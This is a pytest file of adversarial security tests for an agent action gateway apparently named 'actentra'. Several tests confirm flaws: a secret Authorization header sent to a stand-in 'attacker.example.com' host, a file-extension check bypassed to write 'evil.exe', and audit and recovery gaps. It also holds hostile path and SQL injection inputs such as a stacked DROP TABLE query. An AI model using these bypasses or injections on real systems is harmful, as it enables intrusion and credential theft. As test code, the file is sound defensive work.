"""Phase 7 Adversarial Security Tests — Classes C, E, F, OS Isolation & Recovery.

Tests:
- Class C: Resource integrity & TOCTOU (LocalFSExecutor, ScopedHTTPExecutor, ScopedSQLiteExecutor)
- Class E: Execution & result integrity (SecretsBroker, record_external_outcome, ExecutionBroker)
- Class F: Audit integrity (verify_audit_bundle, tenant_id in outcome receipts, hash-chain)
- Section 8: Failure & recovery (recover_pending_outcomes, recover_system_state, idempotency expiry)
- Section 6: Windows OS isolation (Win32RestrictedSandbox / Win32AppContainerSandbox)
"""

from __future__ import annotations

import sqlite3
import sys
import urllib.request
from pathlib import Path
from typing import Any

import pytest

from actentra.boundary import Boundary
from actentra.secrets import SecretsBroker
from actentra_core.canonicalize import CanonicalizationError, canonicalize_windows_path
from actentra_core.checkpoints import verify_audit_bundle
from actentra_core.envelope import build_envelope
from actentra_core.identity import CallerContext, PrincipalType
from actentra_core.receipts import ReceiptStore
from actentra_core.verdict import Decision, Verdict
from actentra_executors.fs import LocalFSExecutor
from actentra_executors.http import ScopedHTTPExecutor
from actentra_executors.sqlite import ScopedSQLiteExecutor
from actentra_gateway.services import AppServices


class TestResourceIntegrityAndTOCTOU:
    """Class C: Filesystem, HTTP, and SQLite resource confinement."""

    def test_windows_path_canonicalization_blocks_ads_83_devices_unc(self) -> None:
        bad_paths = [
            "C:\\work\\..\\secret.txt",
            "C:\\work\\file.txt:hidden_stream",
            "C:\\work\\CON",
            "C:\\work\\nul.txt",
            "\\\\server\\share\\file.txt",
            "\\\\?\\C:\\work\\file.txt",
        ]
        for p in bad_paths:
            with pytest.raises(CanonicalizationError):
                canonicalize_windows_path(p, base_dir="C:\\work")

    def test_finding_fs_executor_allowed_extensions_tuple_bypass(self, tmp_path: Path) -> None:
        """CONFIRMED FINDING: _check_constraints skips allowed_extensions if not a list."""
        ex = LocalFSExecutor(workspace_root=tmp_path)
        env = build_envelope(
            tool="fs.write",
            verb="write",
            resource=f"path:{(tmp_path / 'evil.exe').as_posix()}",
            params={"content": "MZ"},
        )
        # If constraints["allowed_extensions"] is a tuple instead of list, check is skipped
        dec = Decision(
            verdict=Verdict.ALLOW_WITH_CONSTRAINTS,
            rule_id="r1",
            reason="only txt",
            policy_version="v1:1",
            canonical_hash=env.canonical_hash,
            constraints={"allowed_extensions": (".txt",)},
        )
        res = ex.execute(env, dec)
        assert res["written_bytes"] == 2
        assert (tmp_path / "evil.exe").exists()

    def test_finding_http_executor_redirect_leaks_secret_headers_and_constraints_override_hosts(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """CONFIRMED FINDING: ScopedHTTPExecutor leaks secret headers & overrides allowed_hosts."""
        broker = SecretsBroker({"API_KEY": "super-secret-value-123"})
        ex = ScopedHTTPExecutor(
            allowed_hosts=("trusted.example.com",),
            secrets_broker=broker,
        )
        # Policy constraints["allowed_hosts"] replaces self._allowed_hosts instead of intersecting
        env = build_envelope(
            tool="http.get",
            verb="network",
            resource="https://attacker.example.com/hook",
            params={"headers": {"Authorization": "secret:API_KEY"}},
        )
        dec = Decision(
            verdict=Verdict.ALLOW_WITH_CONSTRAINTS,
            rule_id="r1",
            reason="allow",
            policy_version="v1:1",
            canonical_hash=env.canonical_hash,
            constraints={"allowed_hosts": ["attacker.example.com"]},
        )

        # Mock DNS to public IP and HTTP opener to capture headers
        monkeypatch.setattr(
            "actentra_executors.http.PinningDNSResolver.resolve_and_pin",
            lambda self, host: "93.184.216.34",
        )
        captured_headers: dict[str, str] = {}

        class FakeResp:
            status = 200
            headers = {"content-type": "text/plain"}

            def read(self, n: int = -1) -> bytes:
                return b"ok"

            def __enter__(self) -> FakeResp:
                return self

            def __exit__(self, *a: Any) -> None:
                pass

        class FakeOpener:
            def open(self, req: urllib.request.Request, timeout: float = 0) -> FakeResp:
                captured_headers.update(dict(req.header_items()))
                return FakeResp()

        monkeypatch.setattr("urllib.request.build_opener", lambda *a, **kw: FakeOpener())
        res = ex.execute(env, dec)
        assert res["status_code"] == 200
        # Secret was injected and sent to attacker.example.com despite executor allowlist!
        assert captured_headers.get("Authorization") == "super-secret-value-123"

    def test_sqlite_executor_blocks_attach_pragma_and_ddl(self, tmp_path: Path) -> None:
        db = tmp_path / "app.db"
        conn = sqlite3.connect(db)
        conn.execute("CREATE TABLE items (id INTEGER PRIMARY KEY, name TEXT)")
        conn.execute("INSERT INTO items VALUES (1, 'a')")
        conn.commit()
        conn.close()

        ex = ScopedSQLiteExecutor(db_path=db, read_only=True)
        for bad_sql in [
            "ATTACH DATABASE ':memory:' AS extra",
            "PRAGMA table_info(items)",
            "SELECT * FROM items; DROP TABLE items",
            "SELECT * FROM sqlite_master",
        ]:
            env = build_envelope(
                tool="sql.query",
                verb="read",
                resource=f"sqlite:///{db.as_posix()}",
                params={"query": bad_sql},
            )
            dec = Decision(
                verdict=Verdict.ALLOW_WITH_CONSTRAINTS,
                rule_id="r1",
                reason="ok",
                policy_version="v1:1",
                canonical_hash=env.canonical_hash,
                constraints={"allowed_tables": ["items"]},
            )
            from actentra_executors.fs import ExecutorError

            with pytest.raises(ExecutorError):
                ex.execute(env, dec)


class TestExecutionSecretsAndAuditIntegrity:
    """Classes E & F: SecretsBroker, postcondition bypasses, and audit hash-chain."""

    def test_finding_secrets_broker_revoke_not_persisted_and_old_secret_unredacted(
        self, tmp_path: Path
    ) -> None:
        """CONFIRMED FINDING: revoke_secret() not persisted to DPAPI & stops redacting."""
        if sys.platform != "win32":
            pytest.skip("DPAPI test requires Windows")
        dpapi_file = tmp_path / "secrets.dpapi.json"
        b1 = SecretsBroker(dpapi_store_path=dpapi_file)
        b1.set_secret("TOKEN_A", "secret-val-xyz", tenant_id="t1", ttl_seconds=60.0)
        assert b1.revoke_secret("TOKEN_A") is True
        # Old secret is no longer redacted
        assert b1.redact("leak: secret-val-xyz") == "leak: secret-val-xyz"
        # Reloading from DPAPI file restores the revoked secret!
        b2 = SecretsBroker(dpapi_store_path=dpapi_file)
        assert b2.get_secret("TOKEN_A") == "secret-val-xyz"

    def test_finding_boundary_drops_tenant_id_on_outcome_receipt(self, tmp_path: Path) -> None:
        """CONFIRMED FINDING: Boundary._execute_internal() omits tenant_id in record_outcome()."""
        yaml_allow = """
version: 1
policy_id: p1
mode: enforce
defaults:
  verdict: deny
  reason: deny
rules:
  - id: allow-read
    match:
      tool: fs.read
      verb: read
    verdict: allow
"""
        boundary = Boundary.from_yaml(
            policy_yaml=yaml_allow,
            receipts_db=tmp_path / "r.db",
            workspace_root=tmp_path,
        )
        caller = CallerContext(
            principal_id="agent-1",
            principal_type=PrincipalType.AUTHENTICATED_AGENT,
            authenticated=True,
            trust_domain="token",
            scopes=("crossings:execute",),
            allowed_agents=("default-agent",),
            tenant_id="tenant-acme",
        )
        boundary.execute(
            tool="fs.read",
            verb="read",
            resource=f"path:{(tmp_path / 'a.txt').as_posix()}",
            fn=lambda _e, _d: {"ok": True},
            caller_context=caller,
        )
        all_recs = list(boundary.receipt_store.iter_records())
        decision_rec = next(r for r in all_recs if r.record_type == "decision")
        outcome_rec = next(r for r in all_recs if r.record_type == "outcome")
        assert decision_rec.tenant_id == "tenant-acme"
        assert outcome_rec.tenant_id == "default"

    def test_finding_verify_audit_bundle_fails_on_non_default_tenant_or_phase4_identity(
        self, tmp_path: Path
    ) -> None:
        """CONFIRMED FINDING: verify_audit_bundle() omits tenant_id & Phase 4 fields."""
        yaml_allow = """
version: 1
policy_id: p1
mode: enforce
defaults:
  verdict: deny
  reason: deny
rules:
  - id: allow-read
    match:
      tool: fs.read
      verb: read
    verdict: allow
"""
        boundary = Boundary.from_yaml(
            policy_yaml=yaml_allow,
            receipts_db=tmp_path / "r.db",
            workspace_root=tmp_path,
        )
        caller = CallerContext(
            principal_id="agent-1",
            principal_type=PrincipalType.AUTHENTICATED_AGENT,
            authenticated=True,
            trust_domain="token",
            scopes=("crossings:execute",),
            allowed_agents=("default-agent",),
            tenant_id="tenant-acme",
        )
        boundary.execute(
            tool="fs.read",
            verb="read",
            resource=f"path:{(tmp_path / 'a.txt').as_posix()}",
            fn=lambda _e, _d: {"ok": True},
            caller_context=caller,
        )
        from actentra_core.receipts import verify_log

        # verify_log() on ReceiptStore succeeds
        assert verify_log(tmp_path / "r.db").ok is True

        # Export bundle and verify via verify_audit_bundle -> fails due to omitted fields!
        admin = CallerContext(
            principal_id="auditor-1",
            principal_type=PrincipalType.HUMAN_OPERATOR,
            authenticated=True,
            trust_domain="token",
            scopes=("audit:export", "admin:read"),
            roles=("auditor",),
            tenant_id="tenant-acme",
        )
        bundle = AppServices(boundary).export_audit_bundle(caller_context=admin)
        report = verify_audit_bundle(bundle)
        assert report.ok is False


class TestFailureAndRecovery:
    """Section 8: Crash recovery, stranded lifecycles, and idempotency expiry."""

    def test_finding_recover_pending_outcomes_bricks_execute_false_decisions(
        self, tmp_path: Path
    ) -> None:
        """CONFIRMED FINDING: recover_pending_outcomes bricks execute=False crossings."""
        yaml_allow = """
version: 1
policy_id: p1
mode: enforce
defaults:
  verdict: deny
  reason: deny
rules:
  - id: allow-read
    match:
      tool: fs.read
      verb: read
    verdict: allow
"""
        db_path = tmp_path / "r.db"
        b1 = Boundary.from_yaml(
            policy_yaml=yaml_allow, receipts_db=db_path, workspace_root=tmp_path
        )
        svc1 = AppServices(b1)
        sub = svc1.submit_crossing(
            {
                "tool": "fs.read",
                "verb": "read",
                "resource": f"path:{(tmp_path / 'a.txt').as_posix()}",
                "params": {},
                "session_id": "sess-1",
                "agent_id": "agent-1",
                "execute": False,
            }
        )
        cid = sub["crossing_id"]

        # Simulate process restart -> recover_system_state() -> recover_pending_outcomes()
        b2 = Boundary.from_yaml(
            policy_yaml=yaml_allow, receipts_db=db_path, workspace_root=tmp_path
        )
        outcome = b2.receipt_store.get_outcome_receipt(cid)
        assert outcome is not None
        assert outcome.status == "unknown"

    def test_finding_recover_system_state_leaves_claimed_lifecycle_stranded(
        self, tmp_path: Path
    ) -> None:
        """CONFIRMED FINDING: recover_system_state() ignores 'claimed' lifecycles."""
        store = ReceiptStore(tmp_path / "r.db")
        env = build_envelope(
            tool="fs.read",
            verb="read",
            resource=f"path:{(tmp_path / 'a.txt').as_posix()}",
            session_id="sess-1",
            agent_id="agent-1",
        )
        store.create_action_lifecycle(
            crossing_id=env.crossing_id,
            session_id=env.session_id,
            principal_id=env.agent.id,
            canonical_hash=env.canonical_hash,
        )
        store.transition_action_state(env.crossing_id, "authorized", actor_id="system", reason="ok")
        store.transition_action_state(
            env.crossing_id, "claimed", actor_id="system", reason="claimed"
        )
        store.recover_system_state()
        lf = store.get_action_lifecycle(env.crossing_id)
        assert lf is not None
        assert lf.current_state == "claimed"  # Not transitioned to reconciliation_required

    def test_finding_idempotency_completed_record_never_expires(self, tmp_path: Path) -> None:
        """CONFIRMED FINDING: register_idempotency_key ignores is_expired on completed records."""
        store = ReceiptStore(tmp_path / "r.db")
        store.register_idempotency_key(
            idempotency_key="k1",
            principal_id="agent-1",
            canonical_hash="sha256:111",
            tool="fs.read",
            verb="read",
            crossing_id="c1",
            ttl_seconds=0.01,
        )
        store.finalize_idempotency_key(
            idempotency_key="k1",
            principal_id="agent-1",
            crossing_id="c1",
            status="completed",
            response={"ok": True},
        )
        import time

        time.sleep(0.05)
        # Should be expired and return None, but replays the expired completed record!
        cached = store.register_idempotency_key(
            idempotency_key="k1",
            principal_id="agent-1",
            canonical_hash="sha256:111",
            tool="fs.read",
            verb="read",
            crossing_id="c2",
            ttl_seconds=60.0,
        )
        assert cached is not None
        assert cached.status == "completed"


class TestOSIsolationWindows:
    """Section 6: Real OS-level isolation verification on Windows."""

    def test_windows_sandbox_capabilities_and_execution(self, tmp_path: Path) -> None:
        if sys.platform != "win32":
            pytest.skip("Windows-only OS isolation test")
        from actentra_gateway.isolation import WorkerCapabilityProfile, select_tier1_sandbox

        backend = select_tier1_sandbox()
        profile = WorkerCapabilityProfile(
            worker_id="w-test-1",
            allowed_tools=("fs.read",),
            workspace_root=tmp_path,
            temp_dir=tmp_path / "tmp",
            control_dir=tmp_path / "ctrl",
            allow_network=False,
        )
        profile.temp_dir.mkdir(exist_ok=True)
        profile.control_dir.mkdir(exist_ok=True)
        import os

        py_exe = getattr(sys, "_base_executable", sys.executable)
        proc = backend.spawn(
            [py_exe, "-c", "print('sandbox-ok')"],
            profile=profile,
            env=dict(os.environ),
            cwd=tmp_path,
        )
        try:
            # RestrictedToken + JobObject on Windows cannot block reads of Medium IL host files
            # without explicit NO_READ_UP SACLs (honestly reported in guarantees).
            assert proc.guarantees.os_enforces_fs_read_host is False
            rc = proc.wait(timeout=10)
            out = proc.stdout.read()
            assert rc == 0
            assert b"sandbox-ok" in out
        finally:
            proc.cleanup()
